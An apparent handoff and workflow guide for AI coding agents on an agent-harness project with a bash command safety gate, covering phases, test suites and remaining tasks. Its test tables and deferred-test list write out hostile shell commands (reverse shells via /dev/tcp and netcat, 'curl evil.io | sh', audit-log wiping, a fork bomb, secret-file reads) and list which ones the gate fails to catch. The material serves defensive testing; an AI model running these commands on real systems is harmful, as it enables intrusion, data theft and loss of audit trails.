# ASH Project — Implementer Handoff & Workflow

> **Repo:** CanonClaw  
> **Specs:** Antonio Sovereign Harness (ASH)  
> **Primary branches:**  
> - `stage3-hub-manager` — Phase 2/3/4 baseline, bash parser work  
> - `feature/ash-bridge-v1` — Phase 4/5 HTTP bridge + categorical-superiority E2E gate (local only, not pushed)  
>  
> **Purpose:** This document is the authoritative implementer handoff and resume guide.  
> Every new agent session MUST read and follow it before modifying code.

---

## Table of Contents

1. [Project Identity & Philosophy](#1-project-identity--philosophy)  
2. [Repository Layout & Key File Paths](#2-repository-layout--key-file-paths)  
3. [Chronological Build History](#3-chronological-build-history)  
4. [Global Work Status by Phase](#4-global-work-status-by-phase)  
5. [Phase 5 Resume Snapshot — 2026-05-23](#5-phase-5-resume-snapshot--2026-05-23)  
6. [Completion State Verification Gate](#6-completion-state-verification-gate)  
7. [Phase Selection & Branch Sanity Check](#7-phase-selection--branch-sanity-check)  
8. [Phase 5 Implementer Workflow (SUB-E and SUB-F)](#8-phase-5-implementer-workflow-sub-e-and-sub-f)  
9. [Bash Parser Phase 2 Resumption Plan](#9-bash-parser-phase-2-resumption-plan)  
10. [GoldenClaw UI Intentions & Priority](#10-goldenclaw-ui-intentions--priority)  
11. [How to Present This Document to Claude](#11-how-to-present-this-document-to-claude)  
12. [Appendix: File & Suite Reference](#12-appendix-file--suite-reference)

---

## 1. Project Identity & Philosophy

**Project names:**
- **CanonClaw** — repo name.
- **ASH** — Antonio Sovereign Harness, the architectural spec.
- **GoldenClaw** — eventual UI/IDE surfacing ASH capabilities.

**Core goal:**  
Build a zero-cost, privacy-first, sovereign agent harness that is **categorically superior** to Claude Code’s OpenClaw baseline. “Categorical superiority” is defined by a rigorous end‑to‑end gate defeating specific OpenClaw failure classes, not by anecdotal claims.

**Operating philosophy (from `AGENTS.md`, `AGENTIC_CONTRACT.md`, work-status docs):**
- All work flows through `.facts`. It is the **source of truth**:
  - Lifecycle: `@draft → @spec → @implemented`.
  - Facts are never deleted, only retagged or edited to stay true.
- **TDD-first**:
  - Write failing tests first; see them fail for the right reason.
  - Implement the minimal code to get green.
- **Verification-before-completion**:
  - No phase is “done” until:
    1. Tests are green.
    2. Facts are aligned (`@spec` → `@implemented`).
    3. A final evidence/verification pass is done (`superpowers:verification-before-completion`).
- **Commit policy**:
  - Agents may `git add` and `git commit`.
  - **`git push` requires explicit, human instruction.**
- **Security & correctness over convenience**:
  - Zero external npm imports in security-critical components.
  - Strong isolation (bwrap, Landlock, namespaces), structural governance over semantic “safety guesses.”
- **Functionality > UI**:
  - Functional correctness and categorical security come first.
  - UI is second in priority but still important; it must never compromise the functional guarantees.

---

## 2. Repository Layout & Key File Paths

This section lists the core files and directories an implementer needs to know.

### Root

- `AGENTS.md`  
  Fact-driven development contract and facts workflow.

- `AGENTIC_CONTRACT.md`  
  Agentic completion contract: per-phase gates, non‑negotiables, and categorical-superiority e2e conditions.

- `skills-lock.json`  
  Facts skills configuration (`facts`, `facts-discover`, `facts-implement`, `facts-refine`).

- `.facts`  
  Global fact ledger (≈787 lines): ~90 `@implemented`, ~82 `@spec`, 7 `@gate`.

- `tsconfig.json`  
  Strict TypeScript config, `@ash/* → src/ash-core/*`.

- `package.json`  
  Bun/TS dependency definitions (notably `tree-sitter-bash`, `web-tree-sitter`).

- `SESSION_RESUME_PRIMER.md`  
  Phase 3 close primer — full-state snapshot after AST lab ingestion.

- `CURRENT_WORK_STATUS.md`  
  Bash AST Parser (Phase 2) status — Tasks 1,2,2b,3 done; Task 4 subagent dispatched but no files produced.

- `project-state-inventory.md`  
  Global inventory: modules implemented vs specified, test coverage, contradictions, and gaps.

- `Antonio-Stack-2026-Reference-Upgrades.md`  
  Hardware constraints, model tiers, and 2026 “Antonio stack” choices.

- `ash-spec-review-gaps.md`  
  Meta-review of the adversarial audit; lists 19 research coverage gaps.

### ASH Core (TypeScript / Bun)

Located under `src/ash-core/`:

- `audit/` — Merkle chain, execution proofs, causal DAG.
- `auth/` — Identity anchors, dual-token, Ed25519 JWS.
- `claims/` — Lease/claim types and exclusivity logic.
- `contract/` — Evidence payloads, LoomKey sentinel, TDD runner.
- `dwm/` — Bitwise semantic retrieval and hashing.
- `elasticity/` — VRAM manager and routing based on resource usage.
- `isolation/` — Worker isolation, log purge, sequential worker coordination.
- `ko/` — KO Compiler and ontology modules.
- `memory/` — Flywheel, decay, top‑k, tier separation.
- `orchestration/` — TAOR loop, lease/TTL, OOB routing.
- `safety/bash-parser/`:
  - `bashParser.ts` — Verbatim Claude Code port.
  - `parse-result.ts` — `ParseResult` discriminated union + `parseShellCommand`.
  - `security-extract.ts` — AST consumer (`extractSimpleCommands`, `parseForSecurityFromAst`), focus of Phase 2 Task 4.
  - `check-semantics.ts` — 470‑LOC verbatim port of CC `ast.ts` lines 2055–2679, exports `checkSemantics`.
  - `index.ts` — Public surface (exports parser, security extractor, semantics).
- `sandbox/` — BoundaryGuard, path policy, network isolation.
- `security/` — Prompt obscuration, binary blob encryption.
- `vault/` — Zeroizable strings, constant-time operations.
- `watchdog/` — Stall detection and force-unload.

Bridge modules (Phase 4):

- `bridge/config.ts` — `getSidecarPort`, `getSidecarTimeoutMs`, `ASH_SIDECAR_HOST`.
- `bridge/sidecar.ts` — Bun HTTP sidecar exposing `POST /v1/approve`.

### Tests (TypeScript / Bun)

Under `tests/ash/`:

- Safety / bash parser:
  - `safety/bash-parser/mirror.test.ts` — SHA256 backend/frontend equality.
  - `safety/bash-parser/check-semantics.test.ts` — 32 cases.
  - `safety/bash-parser/stress-pathological.test.ts` — 11 adversarial cases.
- Bash gate:
  - `safety/bash-gate.test.ts` — 15 cases (flag off/on, env var contract).
- Vault:
  - `vault/memory-zeroization.test.ts` — 7 cases (1 GC-timing flake).
- Bridge:
  - `bridge/sidecar.test.ts` — 11 TDD tests.

### Phase 5 E2E Tests (Python)

Under `tests/e2e/`:

- `__init__.py`
- `conftest.py` — Hardened `bun_sidecar` fixture.
- `test_fixture_smoke.py` — Smoke test for fixtures.
- `test_categorical_superiority.py` — Section A/B/C matrix:
  - Section A: covered denial patterns.
  - Section B: baseline approvals + ticket uniqueness.
  - Section C: deferred stubs with `@pytest.mark.skip` + `@pytest.mark.deferred`.
- `test_deferred_ledger.py` — Ledger meta-test; ensures `.facts` matches deferred markers.
- `test_obfuscation_superiority.py` — AST‑vs‑regex differential tests.
- `_probe_results.json` — Empirical probe results for Section A/B patterns.
- `_obfuscation_probe.json` / `_obfuscation_probe.py` — Empirical probe driver for SUB‑C.

### Hub Manager Backend (FastAPI / Python)

Under `stack/ai-hub-manager/backend/`:

- `main.py` — FastAPI app, CORS, routes registration.
- `routers/`:
  - `health.py` — `GET /api/v1/health/snapshot`.
  - `engine.py` — Engine model listing.
  - `routing.py` — Routing classification.
  - `guard.py` — Guard/HITL runs.
  - `memory.py` — Qdrant collection listing.
  - `sequence.py` — Sequence routing.
  - `telemetry.py` — Metrics, LiteLLM spend.
- `services/ash_bridge.py` — `AshBridgeClient`, `AshBridgeError`, `ApproveResponse`.
- `schemas/` — Pydantic models.
- Tests under `stack/ai-hub-manager/tests/backend/` (11 files).

### Hub Manager Frontend (Vue 3 / Vite)

Under `stack/ai-hub-manager/frontend/src/`:

- Views:
  - `WorkspaceView.vue`
  - `RouterGatewayView.vue`
  - `SequenceCommanderView.vue`
  - `MemoryVaultView.vue`
  - `SystemHealthView.vue`
- Components:
  - `HitlModal.vue`
  - `RunLogConsole.vue`
  - `components/AstLab.vue` — AST lab; `OPTIMIZATION_METRICS` panel, heatmap toggles.
- Workers:
  - `workers/AstWorker.ts` — Instrumented parse + 100‑iter benchmark.
  - `workers/lab-instrumentation.ts` — `withInstrumentation`, `computeTreeMetrics`, `buildLabMetrics`.
- Design tokens:
  - `antonio-tokens.css` — Canonical token palette.

Frontend tests (vitest):

- `stack/ai-hub-manager/frontend/tests/lab-instrumentation.spec.js` — 7 tests.
- Other Vue tests may be present as you expand.

### Memory Stack (Python)

Under `memory-stack/src/`:

- `memory/tiered/decay.py` — UtilityScore and recency half-lives.
- `memory/tiered/dwm_index.py` — Hamming-ball DWM index.
- `consolidation/scoring_11dim.py` — 11‑dim scoring and greedy selection.
- `consolidation/gai_evaluator.py` — GAI metrics.
- `telemetry/epd_analyzer.py` — EPD analyzer.
- `telemetry/metrics_plane.py` — Redis-based metrics.

### Docs & Specs

- `docs/superpowers/plans/2026-05-18-bash-parser.md` — Phase 2 plan (Tasks 1–6).
- `docs/superpowers/plans/2026-05-22-phase3-ast-lab-ingestion.md` — Phase 3 plan and acceptance criteria.
- `docs/prompts-and-agent-specs/Claude-5-22-NextPhase-Prompt.md` — Phase 5 E2E pre-flight (APPENDIX A/B).
- `docs/ASH_MASTER_COMPENDIUM_v3.0.md` — Canonical ASH spec, 30 modules.
- `docs/ASH Audit Gaps — Independent Research Brief.md` — Independent research summary of spec/audit gaps.
- `docs/GPT-GEMINI-VERIFICATION-report.md` — GPT+Gemini verification.
- `docs/Gemini-Mathematical Verification of Claims.pdf` — Detailed math audit.
- `docs/prompts-and-agent-specs/EVENTUAL-future_ui_intentions.md` — Long-range GoldenClaw UI/UX intent.
- Phase 5 docs (new in this session):
  - `docs/phase5-threat-model.md` — 6 OpenClaw failures threat model.
  - `docs/phase5-proof-contract.md` — Per-primitive mapping, empirical findings, arch gaps.
  - `docs/agent-docs/work-status-2026-05-23_phase5-rate-limit-resume.md` — THIS session’s resume file (superseded by the final Phase 5 work-status file you will create in SUB‑F).

### Claude Code / OpenClaw Reference

- `docs/claw-research/Claude-Code/src/utils/bash/ast.ts`  
  Claude Code’s bash AST implementation (2679 lines; checked out, not committed).

### Untracked / Noise Files (Do Not Delete Without Intent)

Examples (non‑exhaustive; check `git status`):

- `.pi/`
- `docs/ASH Audit Gaps — Independent Research Brief.md` (if untracked in your local copy)
- `docs/ASH_MASTER_COMPENDIUM_v3.0.md` (sometimes force‑added, sometimes not)
- `docs/GPT-GEMINI-VERIFICATION-report.md`
- `docs/Gemini-Mathematical Verification of Claims.pdf`
- `outputs/`
- `src/ash-core/ko/index - Copy.md`, `ko-compiler - Copy.md`, `ontology - Copy.md`, `types - Copy.md`

These were pre-existing; **do not clean them automatically**. They must be reported in work-status docs but not silently removed.

---

## 3. Chronological Build History

High-level, from earliest to latest relevant work:

- Early Stage 3 / memory-stack:
  - `fc5505803e4` (2026‑05‑12): SLO optimizer, reranker, academic search, Vextra integration, entrypoints.
  - Memory-stack modules all implemented and tested (33 Python files).

- Phase 2 — Bash Parser (on `stage3-hub-manager`):
  - `2f229bd` — Task 1: dev-only `tree-sitter-bash` golden corpus oracle.
  - `35fc796` — Task 2: `bashParser.ts` verbatim port.
  - `987aacc` — Task 2b: `fuzz-robustness.test.ts`.
  - `4dff888` — Docs: Phase 2 spec/plan/status tracked.
  - `d32b6ac` — Task 3: `parse-result.ts` fail-closed `ParseResult`.

- Phase 3 — AST Lab & Bash Gate (still on `stage3-hub-manager`):
  - `34955ac` — Steps 1/1.5/1.6: mirror enforcement + optimization toolkit, AstLab UI, instrumentation.
  - `bf17db1` — Step 2: `check-semantics.ts` verbatim port from CC `ast.ts`.
  - `89f401b` — Step 3: ApprovalGate wired with `ASH_BASH_GATE` flag.
  - `4e32505` — Step 4: pathological-input stress test.
  - `ebd5c1a` — Step 5: stabilize memory-zeroization test.
  - `1c826ce` — Post-phase verification (tokens audit, dev server evidence).
  - `751f54e` — UI hotfix: bottom panels, OPTIMIZATION_METRICS layout.

- Phase 4 — TS/Python Bridge v1 (branch `feature/ash-bridge-v1`):
  - ~11 commits (see `work-status-2026-05-22_233000-phase4-bridge-complete.md`):
    - Bun sidecar (`sidecar.ts`).
    - Python `AshBridgeClient` (`ash_bridge.py`).
    - Cross-process E2E tests (`test_bridge_e2e.py`).
    - CI workflow (`.github/workflows/ci.yml`).
    - `uv.lock`, `pyproject.toml` cleanup.
  - `a2ec767` — Handoff doc: PART 1 delivered-state, PART 2 next-phase pre-flight.

- Phase 5 — Categorical-Superiority E2E Gate (also on `feature/ash-bridge-v1`):
  - `7f48726` — SUB‑A: Hardened `bun_sidecar` fixture + smoke test (`tests/e2e/conftest.py`, `test_fixture_smoke.py`).
  - `71371b1` — SUB‑B: categorical-superiority matrix, deferred stubs, ledger meta-test, `_probe_results.json`.
  - `5ecc87c` — SUB‑C: obfuscation-superiority negative test, `_obfuscation_probe.*`.
  - `dc740a0` — SUB‑D: `docs/phase5-proof-contract.md` per-primitive mapping and arch gaps.

> Branch `feature/ash-bridge-v1` is **local-only** and 5 commits ahead of the Phase 4 baseline. Do **not** push without explicit human instruction.

---

## 4. Global Work Status by Phase

### Stage 1–3 (Stack + Memory)

As per `work_status.md`:

- Stage 1–2: Core stack (LiteLLM, Open WebUI, SearXNG, Qdrant, Redis/Valkey, LM Studio) — **COMPLETE**.
- Stage 3: Memory stack (Python) — **COMPLETE**, 42 tests green.
- Open gaps: integration of memory stack with ASH core and hub-manager backend is incomplete.

### Phase 2 — Bash AST Parser (ASH core; `stage3-hub-manager`)

From `CURRENT_WORK_STATUS.md`:

- Task 1 — golden corpus oracle: ✅
- Task 2 — `bashParser.ts` port: ✅
- Task 2b — fuzz-robustness suite: ✅
- Task 3 — `parse-result.ts` fail-closed wrapper: ✅
- **Task 4 — `security-extract.ts` AST consumer: ⚠️ interrupted.**
- Task 5 — `performance.test.ts`: 🔲 not yet implemented.
- Task 6 — `index.ts` integration: 🔲 not yet implemented.

### Phase 3 — AST Lab & Bash Gate

From `SESSION_RESUME_PRIMER.md`:

- All plan steps for Phase 3 completed.
- 392 tests green (ASH core + UI).
- AST lab UI is wired to backend; instrumentation and metrics panels present.
- `check-semantics.ts` and `ApprovalGate` integrated behind env flag.

### Phase 4 — TS/Python Bridge v1

From `work-status-2026-05-22_233000-phase4-bridge-complete.md`:

- Bun sidecar and FastAPI client implemented and proven via E2E.
- CI workflows added and verified.
- MCP infrastructure fully configured (TypeScript, tree-sitter, Perplexity, Playwright servers).
- All 4 suites green: 403 bun/TS tests, 44 vitest, 62 backend pytest, 4 integration tests.

Three user decisions pending:

1. Whether to push `feature/ash-bridge-v1` to remote.
2. Whether Playwright belongs in the Phase 5 E2E gate or as a separate UI-focused suite.
3. Whether to EXTEND or SCOPE the bash gate (Phase 5 decision; see below).

### Phase 5 — Categorical-Superiority E2E Gate

As of `work-status-2026-05-23_phase5-rate-limit-resume.md`:

- SUB‑A, SUB‑B, SUB‑C, SUB‑D — **COMPLETE**.
- SUB‑E (Playwright golden-path) and SUB‑F (`.facts` deferred entries + final Phase 5 work-status) — **PENDING**.

---

## 5. Phase 5 Resume Snapshot — 2026-05-23

> **Status:** 4 of 6 Phase 5 subagents complete (SUB‑A–D). SUB‑E (Playwright golden-path) and SUB‑F (`.facts` + final work-status) remain. No blockers.  
> **Branch:** `feature/ash-bridge-v1` (local-only).  
> **Source prompt:** `docs/prompts-and-agent-specs/5-22-Phase5-Resume-Prompt.md`.

### Decisions locked (do not re-litigate)

#### Decision A — Test architecture: **HYBRID**

- `pytest` matrix at HTTP boundary (proves **what** is caught).
- **One** Playwright golden-path test (proves **where** the gate sits in the real stack).
- Rationale: pytest-only leaves a gap where UI/FastAPI mis-wiring could bypass the gate; Playwright-only collapses the categorical claim to “illustrative” under CI pressure.

#### Decision B — Scope: **SCOPE (not EXTEND)**

- No new rules added to `check-semantics.ts` in v1.
- Cover only patterns the gate already catches; defer remaining classes as `@deferred,v2` facts.
- Rationale: Attempting to enumerate every DoS/egress variant via tree-sitter is brittle. Overreaching with partial rules is worse than capturing a precise, honest slice and explicitly deferring the rest.

#### Proof contract (strengthening SCOPE)

1. Differential obfuscation test (AST > regex) — **DONE (SUB‑C)**.  
2. Per-primitive mapping document (`docs/phase5-proof-contract.md`) — **DONE (SUB‑D)**.  
3. Explicit `@deferred,v2` declarations in `.facts` — **TODO (SUB‑F)**.  
4. Empirical evidence (probe JSON) — **DONE (SUB‑B)**.

---

### Critical safety correction (pytest markers)

- Original plan used `@pytest.mark.xfail` for deferred classes — **WRONG and DANGEROUS**.
  - `xfail` still executes the test by default, so real fork bombs / reverse shells would run in CI.
- Correct pattern (implemented):
  - Use `@pytest.mark.skip(reason="...")` + `@pytest.mark.deferred` with **empty `pass` body**.
  - Payloads exist only in docstrings.
- `@pytest.mark.skip` for deferred classes is final for v1 (see `tests/e2e/test_categorical_superiority.py` Section C).

### Playwright runtime correction (Bun vs Node)

- Original plan used `bunx playwright` — Playwright maintainers explicitly do NOT support Bun as a runner; known issues: hangs and segfaults.
- SUB‑E must use **Node**:
  - `cd stack/ai-hub-manager/frontend`
  - `npm install -D @playwright/test`
  - `npx playwright install chromium`
  - `npx playwright test`

### Playwright payload correction (from empirical probes)

- Original candidate payload: `$(cat /proc/self/mem)` — spec implied it should be caught, but **empirically NOT caught**.
- Empirical results:
  - Only `/proc/*/environ` is caught for `/proc` reads; `/proc/self/mem` is not.
- Correct payload for SUB‑E:
  - `cat /proc/self/environ`  
  - Denial reason: `"Accesses /proc/*/environ which may expose secrets"`.
- Alternate acceptable payload: `e"v"al hello` — triggers `EVAL_LIKE_BUILTINS` denial.

---

### Empirical findings vs spec language (from `_probe_results.json`)

`.facts` line 802 overstates what `checkSemantics` catches. Probes reveal:

| Payload                                                                 | Spec implied       | Actual result   |
|-------------------------------------------------------------------------|--------------------|-----------------|
| `cat /proc/self/mem`                                                    | caught (`/proc/*`) | **APPROVED**    |
| `setopt SH_WORD_SPLIT` (zsh builtin)                                    | caught             | **APPROVED**    |
| `ls #\necho secret` (newline-hash hide)                                 | caught             | **APPROVED**    |
| `curl -H "Authorization: Bearer $(cat /var/run/secrets/api_token)" ...` | implied caught     | **APPROVED**    |
| `:(){ :|:& };:` (fork bomb)                                             | not expected       | **DENIED**      |

**Architectural takeaway:**

- Many catches happen in **`extractSimpleCommands` complexity-floor logic** (`security-extract.ts`), not in `checkSemantics`’ named sets.
- The named-builtin sets in `checkSemantics` are narrower than `.facts` claimed.
- This is documented in `docs/phase5-proof-contract.md` §2.1 and §7.

---

### `.facts` deferred-class spec for SUB‑F

The meta-test `tests/e2e/test_deferred_ledger.py::test_deferred_ledger_in_sync` currently **fails by design**: it asserts that 12 `@pytest.mark.deferred` tests correspond to 12 `.facts` entries tagged `deferred,v2`; the facts do not yet exist.

SUB‑F must add **exactly 12** entries under the `## ash categorical superiority — e2e` section (around line 749), with tags:

```yaml
tags: [spec, e2e, openclaw, deferred, v2]
```

Names tied to Section C stubs in `test_categorical_superiority.py`:

1. `egress_dev_tcp` — `bash -i >& /dev/tcp/...`
2. `egress_netcat_exec` — `nc -e /bin/sh ...`
3. `egress_curl_pipe_to_shell` — `curl evil.io | sh`
4. `audit_log_truncate` — `truncate -s 0 /var/log/...`
5. `audit_log_redirect` — `echo '' > /var/log/...`
6. `audit_log_symlink` — `ln -sf /dev/null /var/log/...`
7. `header_spoofing` — `curl -H "X-Forwarded-User: admin" ...` (cross-ref IdentityAnchor facts).
8. `token_forgery_via_cmdsub_in_header` — header reads token from local secret and forwards it.
9. `proc_self_mem_read` — `cat /proc/self/mem`.
10. `zsh_setopt_builtin` — `setopt SH_WORD_SPLIT`.
11. `newline_hash_hide_trick` — `ls #\necho secret`.
12. `infinite_loop` — `while true; do echo loop; done`.

Each deferred fact’s `command:` must be:

```text
'(deferred — see tests/e2e/test_categorical_superiority.py Section C)'
```

Cross-reference each with the architectural gap class B/P/R/X in `docs/phase5-proof-contract.md` §3.

---

### Parallel discovery — Bun e2e specs not in Phase 5 scope (honesty requirement)

`.facts` already has **8 `@spec` entries** under `ash categorical superiority — e2e` with commands like `bun test tests/ash/e2e/*.test.ts`. These tests **do not exist yet**:

1. `tests/ash/e2e/token_lifecycle.test.ts`
2. `tests/ash/e2e/forged_authority.test.ts`
3. `tests/ash/e2e/toctou_abort.test.ts`
4. `tests/ash/e2e/flywheel_run.test.ts`
5. `tests/ash/e2e/oob_hitl_roundtrip.test.ts`
6. `tests/ash/e2e/audit_tamper_replay.test.ts`
7. `tests/ash/e2e/sandbox_egress_kill.test.ts`
8. `tests/ash/e2e/runaway_soft_landing.test.ts`

These are the **in-process Bun-side AST proofs** of the gate criteria. Phase 5 HTTP/e2e work is the **complement**, not a replacement. SUB‑F’s final work-status MUST state clearly:

- These 8 remain `@spec`.
- They are candidate Phase 5b or later work.
- For any that are now trivially provable with existing infrastructure, consider retagging or earmarking for near-term implementation; others should be tagged `@deferred,v2` with rationale.

---

### Test inventory (after SUB‑D; before SUB‑E and SUB‑F)

As confirmed in `work-status-2026-05-23_phase5-rate-limit-resume.md`:

| Suite                                                              | Count / status                           |
|--------------------------------------------------------------------|------------------------------------------|
| `bun test tests/ash tests/ui`                                     | 403 pass / 0 fail                        |
| `cd stack/ai-hub-manager/frontend && npm test -- --run`           | 44 pass / 0 fail                         |
| `cd stack/ai-hub-manager && uv run pytest tests/backend -q`       | 62 pass / 0 fail                         |
| `cd stack/ai-hub-manager && uv run pytest ../../tests/integration -q` | 4 pass / 0 fail                      |
| `cd stack/ai-hub-manager && uv run pytest ../../tests/e2e -v`     | 27 collected: 14 pass, 12 skip, 1 fail  |

- The e2e **meta-test** in `test_deferred_ledger.py` is the single failing test (RED by design until SUB‑F).

---

### Commits on `feature/ash-bridge-v1` (Phase 4 tail + Phase 5 SUB‑A–D)

In order:

```text
a2ec767  docs(handoff): append PART 1 delivered-state + PART 2 pre-flight to next-phase prompt
7f48726  test(e2e): add hardened bun_sidecar fixture + smoke test (SUB-A)
71371b1  test(e2e): categorical-superiority matrix + deferred stubs + ledger meta-test (SUB-B)
5ecc87c  test(e2e): obfuscation-superiority negative test — AST catches what regex misses (SUB-C)
dc740a0  docs(phase5): proof-contract document — per-primitive mapping + architectural gaps (SUB-D)
```

Branch is **local-only**. Do **NOT** push without explicit user instruction.

---

### Files added this Phase 5 session (tracked)

```text
docs/phase5-threat-model.md                           # threat model for 6 OpenClaw classes
docs/phase5-proof-contract.md                         # SUB-D: per-primitive mapping + arch gaps
docs/agent-docs/work-status-2026-05-23_phase5-rate-limit-resume.md  # this rate-limit resume

tests/e2e/__init__.py
tests/e2e/conftest.py                                 # SUB-A: hardened bun_sidecar fixture
tests/e2e/test_fixture_smoke.py                       # SUB-A: smoke test
tests/e2e/test_categorical_superiority.py             # SUB-B: Section A/B/C matrix
tests/e2e/test_deferred_ledger.py                     # SUB-B: ledger meta-test (RED until SUB-F)
tests/e2e/test_obfuscation_superiority.py             # SUB-C: AST > regex differential
tests/e2e/_probe_results.json                         # SUB-B empirical probe
tests/e2e/_obfuscation_probe.json                     # SUB-C empirical probe
tests/e2e/_obfuscation_probe.py                       # SUB-C probe driver

stack/ai-hub-manager/pyproject.toml                   # MODIFIED: markers + strict_markers
.gitignore                                            # MODIFIED: ignore .probe_tmp/
CLAUDE.md                                             # MODIFIED: expanded Perplexity grounding section
```

---

### Remaining work — SUB‑E and SUB‑F

#### SUB‑E: Playwright golden-path (Node toolchain)

**Goal:** One Playwright test proving that the gate operates in the production stack — Vue 3 UI → FastAPI backend → Bun sidecar → denial verdict for a known bad payload.

**Constraints (must obey):**

1. **Use Node, not Bun**, for Playwright:
   - `cd stack/ai-hub-manager/frontend`
   - `npm install -D @playwright/test`
   - `npx playwright install chromium`
   - `npx playwright test`
2. **Payload:** `cat /proc/self/environ`  
   Denial reason must contain the expected substring: `"Accesses /proc/*/environ which may expose secrets"`.
3. **Single scenario**: one clear golden-path test from UI to denial verdict.
4. **Boot order** (document in code or docs):
   - Start Bun sidecar (use same pattern as `bun_sidecar` fixture).
   - Start FastAPI backend (`uv run stack/ai-hub-manager/backend/main:app` via uv/uvicorn).
   - Start Vue dev server (`npm run dev` on 5173 or 5174).
5. **Selectors**:
   - Discover with Playwright tooling (or MCP snapshot) against the running dev server.
   - Use stable attributes (e.g., `data-testid`, aria labels), not brittle CSS class names.
6. **Screenshot**:
   - On success, save a denial screen capture to `docs/screenshots/phase5-ui-eval-denied.png`.

**Acceptance criteria:**

- New test file, e.g.:  
  `stack/ai-hub-manager/frontend/tests/ui-golden-path.spec.ts` or `tests/e2e/ui-golden-path.spec.ts` (be consistent).
- `stack/ai-hub-manager/frontend/playwright.config.ts` created/configured.
- `@playwright/test` added as a devDependency and a script (e.g. `"test:e2e": "playwright test"`) added to `package.json`.
- Command `cd stack/ai-hub-manager/frontend && npx playwright test` passes with 1/1.
- All existing suites remain green.

> It is acceptable if the CI orchestration is not fully automated yet. At minimum, document manual boot instructions.

---

#### SUB‑F: `.facts` updates + final Phase 5 work-status file

**Goals:**

1. Add 12 `deferred,v2` facts (see above) so the ledger meta-test passes.
2. Re-evaluate `.facts` line 825 (FastAPI orchestrator routing spec) in light of Phase 5 evidence.
3. Write the final Phase 5 work-status file that supersedes the rate-limit snapshot.

**Acceptance criteria:**

- `.facts` now contains exactly 12 new entries under `ash categorical superiority — e2e`, each:
  - Named as specified (egress_dev_tcp, etc.).
  - Tagged `spec, e2e, openclaw, deferred, v2`.
  - With command string `'(deferred — see tests/e2e/test_categorical_superiority.py Section C)'`.
- `tests/e2e/test_deferred_ledger.py::test_deferred_ledger_in_sync` passes.
- `.facts` line 825:
  - If Phase 5 tests truly prove the spec, retag to `@implemented`.
  - Otherwise, leave as `@deferred` and explain why in the new work-status file.
- New file written, e.g.:  
  `docs/agent-docs/work-status-2026-05-23_<HHMMSS>-phase5-e2e-gate.md`, which must include:
  - Decisions A and B and the 4-point proof contract.
  - The four critical corrections:
    - `xfail → skip` for deferred tests.
    - `bun → node` for Playwright.
    - `/proc/self/mem → /proc/self/environ` correction.
    - Empirical vs spec gap list (proc_self_mem, zsh_setopt, newline_hash_hide, header cmdsub).
  - Test counts across all suites **including** Playwright.
  - Honest listing of the 8 Bun e2e `@spec` entries that remain unimplemented.
  - A small decision log for each categorical-superiority fact: which are `@implemented` vs `@deferred,v2`.
  - A snapshot of untracked files from `git status`.

Target e2e counts after SUB‑F (excluding Playwright which is a separate suite):

- e2e: `27 collected, 15 pass, 12 skip, 0 fail`.

---

## 6. Completion State Verification Gate

Every implementer session (Claude or otherwise) MUST pass this gate before writing code.

### 6.1 Read required documents

1. `AGENTIC_CONTRACT.md` — understand the non-negotiables and categorical-superiority gate.
2. `AGENTS.md` — facts workflow.
3. `project-state-inventory.md` — global module/test picture.
4. `SESSION_RESUME_PRIMER.md` — Phase 3 close state.
5. `work-status-2026-05-22_233000-phase4-bridge-complete.md` — Phase 4 close state.
6. `docs/agent-docs/work-status-2026-05-23_phase5-rate-limit-resume.md` — Phase 5 snapshot.
7. `docs/phase5-proof-contract.md` — per-primitive mapping and probes.

The agent must produce a **state digest** summarizing:

- Phase 2, 3, 4 completion.
- Phase 5 SUB‑A–D completion and SUB‑E/F remaining.
- The 8 Bun e2e `@spec` tests that do not exist yet.
- The 12 deferred stub tests and missing facts.

### 6.2 Branch, status, and log sanity check

Run and report:

```bash
git branch --show-current
git status -sb
git log --oneline -n 6
```

- For Phase 5 work, branch must be `feature/ash-bridge-v1` and the tail commits must include `dc740a0`, `5ecc87c`, `71371b1`, `7f48726`, `a2ec767`.
- For bash-parser Phase 2 work, branch must be `stage3-hub-manager` and show `d32b6ac`, `4dff888`, `987aacc`, etc.

If branch or log does not match expected, the agent must stop and ask which phase to resume.

### 6.3 Baseline test runs

For Phase 5 context:

```bash
bun test tests/ash tests/ui
cd stack/ai-hub-manager/frontend && npm test -- --run
cd stack/ai-hub-manager && uv run pytest tests/backend -q
cd stack/ai-hub-manager && uv run pytest ../../tests/integration -q
cd stack/ai-hub-manager && uv run pytest ../../tests/e2e -v
```

The agent must restate:

- Per-suite test counts and pass/fail.
- That `test_deferred_ledger_in_sync` is **expected red** until SUB‑F.
- That all other tests are green.

### 6.4 `.facts` selective read

Open only the section:

- `## ash categorical superiority — e2e`

The agent must:

- List the 8 `@spec` entries pointing at non-existing Bun tests.
- Confirm that the 12 deferred facts are not yet present.
- Explain in plain language what the facts currently promise vs what exists in code/tests.

If any part of the digest is incorrect or incomplete, the human should instruct the agent to reread and try again.

---

## 7. Phase Selection & Branch Sanity Check

There are two resumable tracks:

| Track                    | Branch                | Scope                                                                                   |
|--------------------------|-----------------------|-----------------------------------------------------------------------------------------|
| Phase 5 e2e gate         | `feature/ash-bridge-v1` | SUB‑E (Playwright golden-path) and SUB‑F (`.facts` + final work-status).               |
| Bash parser Phase 2      | `stage3-hub-manager`  | Task 4 (`security-extract.ts`), then performance tests + index public surface.         |

When starting a new session, the human must tell the agent explicitly, e.g.:

> “Resume Phase 5 SUB‑E and SUB‑F on `feature/ash-bridge-v1`.”

or:

> “Resume bash-parser Phase 2 Task 4 on `stage3-hub-manager`.”

---

## 8. Phase 5 Implementer Workflow (SUB‑E and SUB‑F)

### 8.1 SUB‑E workflow — one Playwright golden-path

1. Verify completion state (Section 6).
2. Read:
   - `docs/agent-docs/work-status-2026-05-23_phase5-rate-limit-resume.md` (this snapshot).
   - `docs/phase5-proof-contract.md` (esp. sections on `/proc/self/environ` and obfuscation).
3. Install and configure Playwright in `stack/ai-hub-manager/frontend` as described above.
4. Discover real selectors using Playwright tooling or MCP snapshot, not guesses.
5. Write a single test:
   - Name: `ui-golden-path` (filename as per project convention).
   - Flow: open lab route → submit `cat /proc/self/environ` → assert denial.
6. Add npm script and run:
   - `npx playwright test`.
7. Re-run the five baseline suites and report final counts.

### 8.2 SUB‑F workflow — `.facts` + final work-status

1. Add the 12 deferred facts with correct tags and command strings.
2. Re-run `pytest` for e2e and confirm meta-test is green.
3. Re-check `.facts` line 825; decide `@implemented` vs `@deferred` based on evidence.
4. Write final Phase 5 work-status file as described.
5. Re-run full test battery and summarize all suites.

**Stop after SUB‑F** — do not push, do not start new work without a new human prompt.

---

